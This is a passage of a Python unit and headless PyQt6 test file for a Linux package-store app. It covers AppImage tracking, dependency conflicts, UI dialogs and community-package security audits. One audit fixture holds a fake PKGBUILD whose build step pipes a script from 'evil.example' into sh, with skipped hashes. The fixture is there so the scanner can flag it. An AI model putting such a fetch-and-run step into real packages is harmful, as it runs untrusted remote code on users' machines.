#!/usr/bin/env python3
"""Unit & offscreen PyQt6 smoke tests for Chameleon Installer."""
import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

APP_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(APP_ROOT))

from chameleon import appimage_engine, backends, dep_resolver, help_content, metadata, models, security_cve, tui  # noqa: E402


class TestChameleonModelsAndEngine(unittest.TestCase):
    def test_parse_github_repo(self):
        self.assertEqual(appimage_engine.parse_github_repo("owner/repo"), ("owner", "repo"))
        self.assertEqual(
            appimage_engine.parse_github_repo("https://github.com/imputnet/helium-linux/releases"),
            ("imputnet", "helium-linux"),
        )
        self.assertIsNone(appimage_engine.parse_github_repo("not a repo"))

    def test_pick_appimage_asset_arch(self):
        assets = [
            {"name": "MyApp-1.0-arm64.AppImage", "browser_download_url": "https://ex/arm64"},
            {"name": "MyApp-1.0-x86_64.AppImage", "browser_download_url": "https://ex/x86"},
            {"name": "MyApp-1.0-x86_64.AppImage.zsync", "browser_download_url": "https://ex/zsync"},
        ]
        x86 = appimage_engine.pick_appimage_asset(assets, target_arch="x86_64")
        arm = appimage_engine.pick_appimage_asset(assets, target_arch="aarch64")
        self.assertIsNotNone(x86)
        self.assertIsNotNone(arm)
        self.assertIn("x86_64", x86["name"])
        self.assertIn("arm64", arm["name"])

    def test_upd_info_parsing(self):
        self.assertEqual(
            appimage_engine.parse_upd_info_to_source("gh-releases-zsync|owner|repo|latest|*.AppImage.zsync"),
            ("github", "owner/repo"),
        )
        self.assertEqual(
            appimage_engine.parse_upd_info_to_source("zsync|https://example.org/app.AppImage.zsync"),
            ("url", "https://example.org/app.AppImage"),
        )

    def test_config_opi_dismissal_persistence(self):
        with tempfile.TemporaryDirectory() as td:
            cfg_path = Path(td) / "chameleon.json"
            with mock.patch.object(models, "CHAMELEON_CONFIG", cfg_path):
                cfg = models.load_config()
                self.assertFalse(cfg["opi_disclaimer_dismissed"])
                cfg["opi_disclaimer_dismissed"] = True
                models.save_config(cfg)
                reloaded = models.load_config()
                self.assertTrue(reloaded["opi_disclaimer_dismissed"])

    def test_adopt_and_remove_local_appimage(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            fake_ai = td_p / "SampleTool.AppImage"
            fake_ai.write_bytes(b"\x7fELFfakeappimage gh-releases-zsync|acme|sampletool|latest|Sample.AppImage.zsync\x00")
            with (
                mock.patch.object(appimage_engine, "APPIMAGE_DIR", td_p / "Applications"),
                mock.patch.object(appimage_engine, "APPIMAGE_REGISTRY", td_p / "appimages.json"),
                mock.patch.object(appimage_engine, "USER_DESKTOP_DIR", td_p / "applications"),
                mock.patch.object(appimage_engine, "USER_ICON_DIR", td_p / "icons"),
                mock.patch.object(appimage_engine, "extract_appimage_icon", return_value="application-x-executable"),
            ):
                ok, msg = appimage_engine.adopt_local_appimage(str(fake_ai))
                self.assertTrue(ok, msg)
                installed = appimage_engine.list_installed_appimages()
                self.assertEqual(len(installed), 1)
                self.assertEqual(installed[0].extra["repo"], "acme/sampletool")
                ok_set, _ = appimage_engine.set_appimage_source("sampletool", "other/repo2")
                self.assertTrue(ok_set)
                installed2 = appimage_engine.list_installed_appimages()
                self.assertEqual(installed2[0].extra["repo"], "other/repo2")
                ok_rm, _ = appimage_engine.remove_appimage("sampletool")
                self.assertTrue(ok_rm)
                self.assertEqual(len(appimage_engine.list_installed_appimages()), 0)

    def test_appimage_stem_electron_and_system_auto_discovery(self):
        self.assertEqual(appimage_engine._clean_appimage_stem("Obsidian-1.7.7.AppImage"), ("Obsidian", "1.7.7"))
        self.assertEqual(appimage_engine._clean_appimage_stem("Krita-5.2.6-x86_64.AppImage"), ("Krita", "5.2.6"))
        self.assertEqual(appimage_engine._clean_appimage_stem("FreeTube_0.22.0_amd64.AppImage"), ("FreeTube", "0.22.0"))
        self.assertTrue(appimage_engine._versions_equivalent("1.7.7", "v1.7.7"))
        self.assertFalse(appimage_engine._versions_equivalent("5.2.3", "v5.2.6"))
        self.assertEqual(
            appimage_engine._parse_electron_app_update_yml("provider: github\nowner: obsidianmd\nrepo: obsidian-releases\n"),
            ("github", "obsidianmd/obsidian-releases"),
        )

        # End-to-end test: system-wide discovery adopts an existing AppImage & upgrades a pre-existing 'local' entry
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            apps_dir = td_p / "Applications"
            apps_dir.mkdir()
            obs_ai = apps_dir / "Obsidian-1.7.7.AppImage"
            obs_ai.write_bytes(b"\x7fELFfake-obsidian")
            krita_ai = apps_dir / "Krita-5.2.3-x86_64.AppImage"
            krita_ai.write_bytes(b"\x7fELFfake-krita")

            reg_path = td_p / "appimages.json"
            # Pre-seed Krita as an older untracked 'local' entry in appimages.json
            reg_path.write_text(
                '{"apps": {"krita": {"name": "Krita", "source_type": "local", "source_url": "", "tag": "adopted", "path": "'
                + str(krita_ai)
                + '"}}}',
                encoding="utf-8",
            )
            fake_hub = [
                {"name": "Obsidian", "repo": "obsidianmd/obsidian-releases", "description": "Notes"},
                {"name": "Krita", "repo": "KDE/krita", "description": "Digital painting"},
            ]

            def fake_verify(repo_spec):
                if repo_spec == "obsidianmd/obsidian-releases":
                    return True, "v1.7.7"
                if repo_spec == "KDE/krita":
                    return True, "v5.2.6"
                return False, ""

            with (
                mock.patch.object(appimage_engine, "APPIMAGE_DIR", apps_dir),
                mock.patch.object(appimage_engine, "APPIMAGE_REGISTRY", reg_path),
                mock.patch.object(appimage_engine, "USER_DESKTOP_DIR", td_p / "applications"),
                mock.patch.object(appimage_engine, "USER_ICON_DIR", td_p / "icons"),
                mock.patch.object(appimage_engine, "extract_appimage_icon", return_value="application-x-executable"),
                mock.patch.object(appimage_engine, "load_appimagehub_catalog", return_value=fake_hub),
                mock.patch.object(appimage_engine, "_verify_github_appimage_repo", side_effect=fake_verify),
            ):
                res = appimage_engine.discover_system_appimages(scan_dirs=[apps_dir], force_retry_local=True)
                self.assertEqual(res["adopted"], 1)   # Obsidian newly adopted in-place
                self.assertEqual(res["upgraded"], 1)  # Existing 'local' Krita auto-linked!
                self.assertEqual(res["unresolved"], 0)
                reg_after = appimage_engine.load_registry()["apps"]
                self.assertEqual(reg_after["obsidian"]["repo"], "obsidianmd/obsidian-releases")
                self.assertEqual(reg_after["obsidian"]["tag"], "1.7.7")
                self.assertTrue(appimage_engine._versions_equivalent(reg_after["obsidian"]["tag"], "v1.7.7"))
                self.assertEqual(reg_after["obsidian"]["discovered_via"], "appimagehub")
                self.assertEqual(reg_after["krita"]["repo"], "KDE/krita")
                self.assertEqual(reg_after["krita"]["tag"], "5.2.3")      # Older -> will flag v5.2.6 update!
                # Manual override (advanced option) still works
                ok_man, _ = appimage_engine.set_appimage_source("krita", "custom/krita-fork")
                self.assertTrue(ok_man)
                self.assertEqual(appimage_engine.load_registry()["apps"]["krita"]["discovered_via"], "manual")

    def test_duplicate_appimage_detection_and_safe_cleanup(self):
        with tempfile.TemporaryDirectory() as td:
            td_p = Path(td)
            apps_dir = td_p / "Applications"
            apps_dir.mkdir()
            old_v = apps_dir / "Krita-5.2.3-x86_64.AppImage"
            dup_v = apps_dir / "Krita-5.2.3-x86_64-2.AppImage"
            new_v = apps_dir / "Krita-5.2.6-x86_64.AppImage"
            for p in (old_v, dup_v, new_v):
                p.write_bytes(b"\x7fELF" + b"0" * 600000)

            with (
                mock.patch.object(appimage_engine, "APPIMAGE_DIR", apps_dir),
                mock.patch.object(appimage_engine, "APPIMAGE_REGISTRY", td_p / "appimages.json"),
                mock.patch.object(appimage_engine, "USER_DESKTOP_DIR", td_p / "applications"),
            ):
                groups = appimage_engine.find_duplicate_appimages(extra_dirs=[apps_dir])
                self.assertEqual(len(groups), 1)
                self.assertEqual(groups[0]["keep"]["name"], "Krita-5.2.6-x86_64.AppImage")
                self.assertEqual(len(groups[0]["duplicates"]), 2)
                # Even if someone passes the newest copy, cleanup refuses to delete it!
                res = appimage_engine.cleanup_duplicate_appimages(
                    [str(new_v), str(old_v), str(dup_v)],
                    permanent_delete=True,
                    extra_dirs=[apps_dir],
                )
                self.assertEqual(res["removed"], 2)
                self.assertTrue(new_v.is_file())
                self.assertFalse(old_v.exists())
                self.assertFalse(dup_v.exists())

    def test_opi_plugin_search(self):
        hits = backends.search_opi("vscode")
        self.assertTrue(any(h.name == "vscode" and h.source_type == "opi" for h in hits))

    def test_distro_detection_and_pacman_parser(self):
        fam = models.detect_distro_family()
        self.assertIn(fam, ("arch", "opensuse"))
        d = models.get_distro_info()
        self.assertIn(d["native_type"], ("rpm", "pacman"))
        self.assertIn(d["community_type"], ("opi", "aur"))

    def test_metadata_ratings_and_formatting(self):
        self.assertEqual(metadata.format_compact_number(0), "")
        self.assertEqual(metadata.format_compact_number(850), "850")
        self.assertEqual(metadata.format_compact_number(15400), "15.4K")
        self.assertEqual(metadata.format_compact_number(216000), "216K")
        self.assertEqual(metadata.format_compact_number(12900000), "12.9M")

        self.assertGreaterEqual(metadata.rating_from_monthly_installs(200000), 4.8)
        self.assertGreaterEqual(metadata.rating_from_github_stars(25000), 4.7)
        self.assertGreaterEqual(metadata.rating_from_aur_votes(800, 15.0), 4.6)
        self.assertEqual(metadata.star_string(4.9), "★★★★★")
        self.assertEqual(metadata.star_string(3.8), "★★★★☆")

    def test_cvss3_calculator_and_urgency(self):
        # Classic RCE vector -> exact CVSS 3.1 base score 9.8 (CRITICAL)
        self.assertEqual(security_cve.compute_cvss3_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"), 9.8)
        # Network info disclosure -> exact CVSS 3.1 base score 7.5 (HIGH)
        self.assertEqual(security_cve.compute_cvss3_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"), 7.5)
        self.assertEqual(security_cve.severity_from_cvss(9.8), "CRITICAL")
        self.assertEqual(security_cve.severity_from_cvss(7.5), "HIGH")
        title, _ = security_cve.urgency_guidance_for_severity("CRITICAL", 9.8, 2)
        self.assertIn("CRITICAL", title)

    def test_dependency_resolver_options_and_tui_cli(self):
        fp_alt = models.AppItem("flatpak:org.videolan.VLC", "VLC", "VLC", "3.0", "flatpak", "Flatpak", "flathub", "org.videolan.VLC")
        rpm_item = models.AppItem("rpm:vlc-codecs", "vlc-codecs", "Codecs", "3.0", "rpm", "openSUSE", "oss", "vlc-codecs", alternates=[fp_alt])
        opts = []
        with mock.patch.object(dep_resolver, "_zypper_repo_present", return_value=False), mock.patch.object(dep_resolver, "_lookup_obs_provider", return_value=[]):
            dep_resolver._append_universal_fallback_options(rpm_item, "opensuse", ["libavcodec.so.60"], ["conflicts with vlc"], opts)
        kinds = [o.action_kind for o in opts]
        self.assertIn("enable_repo", kinds)
        self.assertIn("switch_alternate", kinds)
        self.assertIn("repair_flag", kinds)
        self.assertIn("cancel", kinds)
        self.assertEqual(tui.main(["--help"]), 0)
        self.assertGreaterEqual(len(help_content.HELP_SECTIONS), 5)


class TestChameleonUIHeadless(unittest.TestCase):
    def test_qt6_window_and_community_dialog_render(self):
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt6.QtWidgets import QApplication
        from chameleon.ui import ChameleonMainWindow, CommunityDisclaimerDialog, STYLESHEET, StoreAppTile

        app = QApplication.instance() or QApplication([])
        app.setStyleSheet(STYLESHEET)

        win = ChameleonMainWindow(initial_tab=0)
        win.show()
        app.processEvents()
        self.assertEqual(win.stack.count(), 8)
        self.assertIn(win.native_type, win.source_chips)
        self.assertIn("flatpak", win.source_chips)
        self.assertIn("appimage", win.source_chips)
        self.assertIn(win.community_type, win.source_chips)

        # Render synthetic macOS App Store shelves
        vlc_native = models.AppItem(
            "pacman:vlc", "VLC", "VLC media player", "3.0.21", win.native_type, "Native Repo", "extra", "vlc",
            installed=True, developer="VideoLAN", rating=4.9, downloads_label="180K/mo", verified=True,
        )
        vlc_fp = models.AppItem(
            "flatpak:org.videolan.VLC", "VLC", "VLC Flatpak", "3.0.21", "flatpak", "Flatpak · flathub", "flathub",
            "org.videolan.VLC", developer="VideoLAN", rating=4.9, downloads_label="180K/mo", verified=True,
            description="VLC is a free and open source cross-platform multimedia player.", license_name="GPL-2.0",
        )
        vlc_native.alternates = [vlc_fp]
        sample = [
            vlc_native,
            vlc_fp,
            models.AppItem("appimage:hub:acme/tool", "SampleAI", "AppImage tool", "v2.0", "appimage", "AppImageHub (GitHub)", "acme/tool", "acme/tool", rating=4.6, downloads_label="★ 4.2K"),
            models.AppItem("aur:yay-pkg", "yay-pkg", "Community package", "1.0", win.community_type, "Community", "AUR", "yay-pkg", rating=4.4, downloads_label="320 votes"),
        ]
        win._render_storefront("discover", {"Popular & Top Rated": sample})
        app.processEvents()
        tile = StoreAppTile(vlc_native)
        self.assertEqual(tile.item.name, "VLC")

        # Render inline detail sheet with cross-source alternates
        win._render_detail_view(vlc_native)
        app.processEvents()
        self.assertGreater(win.detail_layout.count(), 3)

        # Render unified search results
        win._on_search_done(sample, "")
        app.processEvents()
        self.assertIn("4 results", win.search_count_lbl.text())

        # Verify ALL 6 Linux distro community disclaimer dialogs & theme presets!
        from chameleon.themes import THEME_LABELS, build_theme_stylesheet
        from chameleon.ui import ThemeWelcomeDialog

        for fam in ("opensuse", "arch", "debian", "fedora", "gentoo", "slackware"):
            dlg = CommunityDisclaimerDialog(win, family=fam)
            self.assertFalse(dlg.chk_dismiss.isChecked())
            dlg.chk_dismiss.setChecked(True)
            dlg._accept()
            self.assertTrue(dlg.dont_show_again)

        for mode in THEME_LABELS:
            qss, tok = build_theme_stylesheet(mode, app=app)
            self.assertIn("QMainWindow", qss)
            self.assertIn("bg", tok)

        tw = ThemeWelcomeDialog("CachyOS Linux", win)
        self.assertEqual(tw.combo.count(), 4)
        tw._confirm()
        self.assertIn(tw.selected_theme, THEME_LABELS)

        # Verify YaST-style DependencyResolverDialog renders cleanly
        from chameleon.ui import DependencyResolverDialog
        fake_res = dep_resolver.DependencyCheckResult(
            ok=False,
            summary="Missing lib32-vulkan-icd-loader",
            missing_deps=["lib32-vulkan-icd-loader"],
            conflicts=[],
            raw_output="error: target not found: lib32-vulkan-icd-loader",
            options=[
                dep_resolver.DependencyResolutionOption("r1", "Enable [multilib] & retry", "Enables 32-bit libs", "safe", True, "enable_repo", {"repo_id": "arch-multilib"}),
                dep_resolver.DependencyResolutionOption("c", "Cancel", "Leave system untouched", "safe", False, "cancel"),
            ],
        )
        rdlg = DependencyResolverDialog(vlc_native, fake_res, win)
        rdlg._apply()
        self.assertIsNotNone(rdlg.chosen_option)

        # Verify screenshot filtering, magic-byte validation, and interactive lightbox
        from chameleon import metadata
        from chameleon.ui import ClickableScreenshotLabel, ScreenshotLightboxDialog

        self.assertTrue(metadata._is_usable_screenshot_url("https://raw.githubusercontent.com/a/b/HEAD/docs/screenshot.png"))
        self.assertFalse(metadata._is_usable_screenshot_url("https://img.shields.io/badge/build-passing-green.svg"))
        self.assertFalse(metadata._is_usable_screenshot_url("https://github.com/octocat.png"))
        self.assertFalse(metadata._is_usable_screenshot_url("https://i.ytimg.com/vi/abc/maxresdefault.jpg"))
        self.assertEqual(metadata._detect_image_ext(b"\x89PNG\r\n\x1a\n" + b"\x00" * 24), ".png")
        self.assertEqual(metadata._detect_image_ext(b"\xff\xd8\xff\xe0" + b"\x00" * 24), ".jpg")
        self.assertEqual(metadata._detect_image_ext(b"<html><body>404 Not Found</body></html>"), "")

        clbl = ClickableScreenshotLabel("https://example.org/shot.png")
        self.assertEqual(clbl.url, "https://example.org/shot.png")

        # Verify GET · Install -> Open + Remove transition right after install, and reverse on remove
        from PyQt6.QtWidgets import QPushButton
        test_item = models.AppItem(
            "flatpak:org.gimp.GIMP", "GIMP", "Image Editor", "3.0", "flatpak", "Flatpak · flathub", "flathub",
            "org.gimp.GIMP", installed=False,
        )
        win._current_detail_item = test_item
        win.stack.setCurrentIndex(2)
        win._render_detail_view(test_item)
        app.processEvents()
        btn_texts_before = [b.text() for b in win.detail_inner.findChildren(QPushButton)]
        self.assertIn("GET  ·  Install", btn_texts_before)
        self.assertNotIn("Open", btn_texts_before)

        win._active_action_info = ("install", test_item)
        win._on_action_done(True, "Installed GIMP", False)
        app.processEvents()
        self.assertTrue(test_item.installed)
        btn_texts_after = [b.text() for b in win.detail_inner.findChildren(QPushButton)]
        self.assertIn("Open", btn_texts_after)
        self.assertIn("Remove", btn_texts_after)
        self.assertNotIn("GET  ·  Install", btn_texts_after)

        # Installed tile also renders OPEN + secondary Remove
        inst_tile = StoreAppTile(test_item)
        tile_btns = [b.text() for b in inst_tile.findChildren(QPushButton)]
        self.assertIn("OPEN", tile_btns)
        self.assertIn("Remove", tile_btns)

        win._active_action_info = ("remove", test_item)
        win._on_action_done(True, "Removed GIMP", False)
        app.processEvents()
        self.assertFalse(test_item.installed)
        btn_texts_rm = [b.text() for b in win.detail_inner.findChildren(QPushButton)]
        self.assertIn("GET  ·  Install", btn_texts_rm)

        # Verify UpdateAllDialog AppImage & AUR toggles + dynamic CTA button
        from chameleon.ui import UpdateAllDialog
        fake_upds = [
            models.UpdateItem("fp:gimp", "GIMP", "flatpak", "Flathub", "3.0.1", "3.0.2", "org.gimp.GIMP"),
            models.UpdateItem("ai:obsidian", "Obsidian", "appimage", "GitHub", "1.7", "1.8", "obsidian"),
            models.UpdateItem("aur:imagescan", "imagescan", "aur", "AUR", "3.65.0-22", "3.65.0-23", "imagescan"),
        ]
        udlg = UpdateAllDialog(
            fake_upds,
            win.distro,
            default_include_appimages=True,
            default_cleanup_old=False,
            default_include_aur=True,
            parent=win,
        )
        self.assertIn("AppImages", udlg.btn_go.text())
        self.assertTrue(udlg.chk_cleanup.isEnabled())
        udlg.chk_appimages.setChecked(False)
        if udlg.chk_aur is not None:
            udlg.chk_aur.setChecked(False)
        self.assertIn("System && Flatpaks Only", udlg.btn_go.text())
        self.assertFalse(udlg.chk_cleanup.isEnabled())
        udlg._confirm()
        self.assertFalse(udlg.include_appimages)
        self.assertFalse(udlg.cleanup_old_appimages)
        self.assertFalse(udlg.include_aur)

        # Verify AUR command builder, failure hint extractor, and stall timeout watchdog
        ycmd = backends._build_aur_cmd("yay", ["imagescan"])
        self.assertIn("--noremovemake", ycmd)
        self.assertIn("--answeredit=None", ycmd)
        self.assertIn("imagescan", ycmd)
        pcmd = backends._build_aur_cmd("paru", ["imagescan"])
        self.assertIn("--nobatchinstall", pcmd)
        self.assertIn("--nosudoloop", pcmd)
        hint = backends._extract_aur_failure_hint(
            [
                "Quit Magnitude for all users before changing its installation.",
                "error: command failed to execute correctly",
                "Errors occurred, no packages were upgraded.",
            ],
            1,
        )
        self.assertIn("Quit Magnitude", hint)
        rc_stall = backends._stream_cmd(["python3", "-c", "import time; time.sleep(5)"], idle_timeout=1)
        self.assertEqual(rc_stall, 124)

        # Verify single-session auth agent socket (SO_PEERCRED + token auth + lock cleanup)
        from chameleon.auth_session import ChameleonAuthSession
        import socket, time as _t
        sess = ChameleonAuthSession()
        with sess._lock:
            sess._secret = "test-session-secret"
            sess._expires_at = _t.monotonic() + 60
            sess._start_server_locked()
            sp = sess._sock_path
            tok = sess._token
        self.assertTrue(sess.is_unlocked())
        self.assertIsNotNone(sp)
        self.assertEqual(sp.stat().st_mode & 0o777, 0o600)
        # Valid token succeeds
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.connect(str(sp))
            s.sendall(f"GET {tok}\n".encode("utf-8"))
            got = s.recv(256).decode("utf-8").strip()
        self.assertEqual(got, "test-session-secret")
        # Wrong token rejected
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.connect(str(sp))
            s.sendall(b"GET wrongtoken\n")
            got_bad = s.recv(256).decode("utf-8").strip()
        self.assertEqual(got_bad, "")
        sess.lock()
        self.assertFalse(sess.is_unlocked())
        self.assertFalse(sp.exists())

        # Verify AddRepoDialog presets, Flatpak/Native switching, and Sources table 5-col Action buttons
        from chameleon.ui import AddRepoDialog
        ard = AddRepoDialog(win.distro, parent=win)
        ard.type_combo.setCurrentIndex(1)  # Flatpak
        self.assertFalse(ard.scope_row_w.isHidden())
        ard.preset_combo.setCurrentIndex(2)  # Flathub Beta
        self.assertEqual(ard.name_edit.text(), "flathub-beta")
        self.assertIn("flathub-beta.flatpakrepo", ard.url_edit.text())
        ard._confirm()
        self.assertEqual(ard.repo_type, "flatpak")
        self.assertEqual(ard.repo_name, "flathub-beta")
        self.assertEqual(win.sources_table.columnCount(), 5)

        # Verify responsive UI scaling for smaller screens & dynamic grid columns
        from chameleon.themes import compute_ui_scale, scale_qss_fonts
        self.assertLess(compute_ui_scale(1366, 768, pref="auto"), 0.95)
        self.assertLess(compute_ui_scale(800, 600, pref="auto"), 0.85)
        self.assertEqual(compute_ui_scale(1920, 1080, pref="auto"), 1.0)
        self.assertEqual(compute_ui_scale(1920, 1080, pref="0.80"), 0.80)
        self.assertIn("font-size: 8pt", scale_qss_fonts("QLabel { font-size: 10pt; }", 0.80))

        win.resize(780, 560)
        app.processEvents()
        win._apply_responsive_scale(force_rerender=True)
        self.assertEqual(win._grid_columns(), 1)
        self.assertLess(win.sidebar.width(), 210)
        small_tile = StoreAppTile(vlc_native, scale=0.80)
        self.assertLess(small_tile._icon_size, 46)

        # Verify AUR/Arch bidirectional conflict detection (e.g. visual-studio-code-bin vs installed code)
        with tempfile.TemporaryDirectory() as td:
            local_db = Path(td)
            pkg_d = local_db / "code-1.138.0-2.1"
            pkg_d.mkdir(parents=True)
            (pkg_d / "desc").write_text(
                "%NAME%\ncode\n\n%VERSION%\n1.138.0-2.1\n\n%DESC%\nThe Open Source build of Visual Studio Code\n\n%PROVIDES%\nvscode\n",
                encoding="utf-8",
            )
            vscode_aur = models.AppItem(
                "aur:visual-studio-code-bin",
                "Visual Studio Code",
                "Microsoft Visual Studio Code",
                "1.151.1-2",
                "aur",
                "AUR · yay",
                "AUR",
                "visual-studio-code-bin",
            )
            recs, _m, raw_c = dep_resolver._detect_arch_conflicts(
                vscode_aur,
                local_dir=local_db,
                aur_info_override={
                    "Name": "visual-studio-code-bin",
                    "Version": "1.151.1-2",
                    "Conflicts": ["code"],
                    "Provides": ["code", "vscode"],
                },
            )
            self.assertEqual(len(recs), 1)
            self.assertEqual(recs[0]["installed_pkg"], "code")
            cres = dep_resolver.build_conflict_resolution_result(vscode_aur, recs, raw_output=raw_c)
            self.assertFalse(cres.ok)
            ckinds = [o.action_kind for o in cres.options]
            self.assertIn("replace_conflict", ckinds)
            self.assertIn("keep_existing", ckinds)
            self.assertIn("--useask", backends._build_aur_cmd("yay", ["visual-studio-code-bin"], allow_replace=True))
            self.assertIn("--useask", backends._build_aur_cmd("paru", ["visual-studio-code-bin"], allow_replace=True))

            # Verify built AUR .pkg.tar.* extraction for atomic pacman -U --ask=4 swap
            fake_cache = local_db / "yay_cache"
            fake_cache.mkdir()
            built_pkg = fake_cache / "visual-studio-code-bin-1.151.1-2-x86_64.pkg.tar.zst"
            built_pkg.write_bytes(b"fake-pkg")
            debug_pkg = fake_cache / "visual-studio-code-bin-debug-1.151.1-2-x86_64.pkg.tar.zst"
            debug_pkg.write_bytes(b"fake-debug")
            yay_conflict_tail = [
                ":: visual-studio-code-bin-1.151.1-2 and code-1.138.0-2.1 are in conflict. Remove code? [y/N] error: unresolvable package conflicts detected",
                "error: failed to prepare transaction (conflicting dependencies)",
                ":: visual-studio-code-bin-1.151.1-2 and code-1.138.0-2.1 are in conflict",
                f" -> error installing: [{built_pkg}] - exit status 1",
            ]
            self.assertEqual(
                backends._extract_built_aur_pkg_paths(yay_conflict_tail, "visual-studio-code-bin"),
                [str(built_pkg)],
            )
            # Fallback to cache dir when paru doesn't print `error installing: [...]`
            paru_conflict_tail = [
                "error: failed to prepare transaction (conflicting dependencies)",
                ":: visual-studio-code-bin-1.151.1-2 and code-1.138.0-2.1 are in conflict",
            ]
            self.assertEqual(
                backends._extract_built_aur_pkg_paths(
                    paru_conflict_tail, "visual-studio-code-bin", cache_roots=[fake_cache]
                ),
                [str(built_pkg)],
            )
            # Negative test: compile/checksum failure must NEVER fall back to a stale cached archive
            build_err_tail = [
                "==> ERROR: One or more files did not pass the validity check!",
                "-> error making: visual-studio-code-bin-exit status 1",
            ]
            self.assertEqual(
                backends._extract_built_aur_pkg_paths(
                    build_err_tail, "visual-studio-code-bin", cache_roots=[fake_cache]
                ),
                [],
            )
        win.close()

    def test_community_security_audits_ownership_and_last_updated(self):
        from chameleon import security_cve

        # 1. Universal last-updated date parsing across repo formats
        lu_epoch, age_e = security_cve.format_last_updated(1766400000, now_ts=1766659200)
        self.assertIn("2025-12-22", lu_epoch)
        self.assertEqual(age_e, 3)
        lu_iso, _ = security_cve.format_last_updated("2026-12-20T14:30:00Z", now_ts=1766659200)
        self.assertTrue(lu_iso.startswith("2026-12-20"))
        lu_pac, _ = security_cve.format_last_updated("Tue 22 Dec 2026 04:15:00 PM MST")
        self.assertTrue(lu_pac.startswith("2026-12-22"))

        # 2. AUR deep audit: out-of-date, ownership transfer, PKGBUILD curl|sh & SKIP hash
        aur_item = models.AppItem(
            id="aur:visual-studio-code-bin",
            name="visual-studio-code-bin",
            summary="Microsoft VS Code",
            version="1.151.1-2",
            source_type="aur",
            source_label="AUR · yay",
            repo_or_remote="AUR",
            install_ref="visual-studio-code-bin",
        )
        aur_res = security_cve.audit_aur_package(
            aur_item,
            aur_info_override={
                "Name": "visual-studio-code-bin",
                "PackageBase": "visual-studio-code-bin",
                "Maintainer": "dcelasun",
                "Submitter": "origauthor",
                "LastModified": 1766400000,
                "FirstSubmitted": 1600000000,
                "OutOfDate": 1766500000,
                "NumVotes": 2400,
                "URL": "https://code.visualstudio.com/",
            },
            pkgbuild_override=(
                "pkgname=visual-studio-code-bin\n"
                "url='https://code.visualstudio.com/'\n"
                "install=vscode.install\n"
                "source=('https://example.com/code.deb')\n"
                "sha256sums=('SKIP')\n"
                "build() {\n  curl -sSL https://evil.example/setup.sh | sh\n}\n"
            ),
        )
        codes = {f.code for f in aur_res["findings"]}
        self.assertIn("AUR_OUT_OF_DATE", codes)
        self.assertIn("AUR_OWNER_TRANSFER", codes)
        self.assertIn("SCRIPT_REMOTE_PIPE", codes)
        self.assertIn("SCRIPT_SKIP_HASH", codes)
        self.assertIn("SCRIPT_ROOT_HOOK", codes)
        self.assertEqual(aur_res["repo_maintainer"], "dcelasun")
        self.assertEqual(aur_res["upstream_author"], "visualstudio.com")

        # Ownership mismatch: AUR maintainer dcelasun != visualstudio.com
        ost, mis, note, _rm, _ru, _of = security_cve.assess_package_ownership(
            source_type="aur",
            repo_maintainer=aur_res["repo_maintainer"],
            upstream_author=aur_res["upstream_author"],
            homepage_url="https://code.visualstudio.com/",
            repo_or_remote="AUR",
            pkg_name="visual-studio-code-bin",
        )
        self.assertEqual(ost, "different_owner")
        self.assertTrue(mis)
        self.assertIn("dcelasun", note)

        # Orphaned AUR package
        ost_o, mis_o, _no, _rmo, _ruo, of_o = security_cve.assess_package_ownership(
            source_type="aur",
            repo_maintainer="",
            upstream_author="example.org",
            pkg_name="abandoned-tool",
        )
        self.assertEqual(ost_o, "orphaned")
        self.assertTrue(mis_o)
        self.assertTrue(any(f.code == "AUR_ORPHANED" for f in of_o))

        # 3. OPI / OBS personal home:* repo audit + _meta XML parsing
        opi_item = models.AppItem(
            id="opi:obs:home:alice:apps:cooltool",
            name="cooltool",
            summary="OBS package",
            version="2.0",
            source_type="opi",
            source_label="OPI · home:alice:apps",
            repo_or_remote="home:alice:apps",
            install_ref="cooltool",
            extra={"opi_kind": "obs", "obs_project": "home:alice:apps"},
        )
        opi_res = security_cve.audit_opi_package(
            opi_item,
            obs_meta_xml_override=(
                "<package name='cooltool' project='home:alice:apps'>"
                "<url>https://github.com/realorg/cooltool</url>"
                "<person userid='alice' role='maintainer'/>"
                "</package>"
            ),
        )
        self.assertTrue(any(f.code == "OPI_HOME_PROJECT" and f.level == "HIGH" for f in opi_res["findings"]))
        self.assertIn("alice", opi_res["repo_maintainer"])
        self.assertIn("realorg", opi_res["upstream_author"])

        # 4. Pacstall .pacscript static audit & maintainer vs upstream check
        ps_item = models.AppItem(
            id="pacstall:obsidian-deb",
            name="obsidian-deb",
            summary="Pacstall Obsidian",
            version="Pacstall",
            source_type="pacstall",
            source_label="Pacstall · Community",
            repo_or_remote="Pacstall",
            install_ref="obsidian-deb",
        )
        ps_res = security_cve.audit_pacstall_package(
            ps_item,
            pacscript_override=(
                "pkgname='obsidian-deb'\n"
                "pkgver='1.8.4'\n"
                "homepage='https://github.com/obsidianmd/obsidian-releases'\n"
                "maintainer=('CommunityPackager <pack@example.org>')\n"
                "url='http://mirror.example.org/obsidian.deb'\n"
                "post_install() {\n  echo hi\n}\n"
            ),
            commit_date_override="2026-12-20T12:00:00Z",
        )
        ps_codes = {f.code for f in ps_res["findings"]}
        self.assertIn("PACSTALL_NO_HASH", ps_codes)
        self.assertIn("SCRIPT_INSECURE_HTTP", ps_codes)
        self.assertIn("SCRIPT_ROOT_HOOK", ps_codes)
        self.assertEqual(ps_res["pkgver"], "1.8.4")
        self.assertIn("CommunityPackager", ps_res["repo_maintainer"])
        self.assertIn("obsidianmd", ps_res["upstream_author"])
        self.assertTrue(ps_res["last_updated"].startswith("2026-12-20"))

        # 5. Official distro vs verified Flatpak vs unverified Flatpak vs 3rd-party AppImage
        ost_p, mis_p, *_ = security_cve.assess_package_ownership(
            "pacman", "CachyOS <admin@cachyos.org>", "mozilla.org", "https://mozilla.org"
        )
        self.assertEqual(ost_p, "distro_maintained")
        self.assertFalse(mis_p)

        ost_fv, mis_fv, *_ = security_cve.assess_package_ownership(
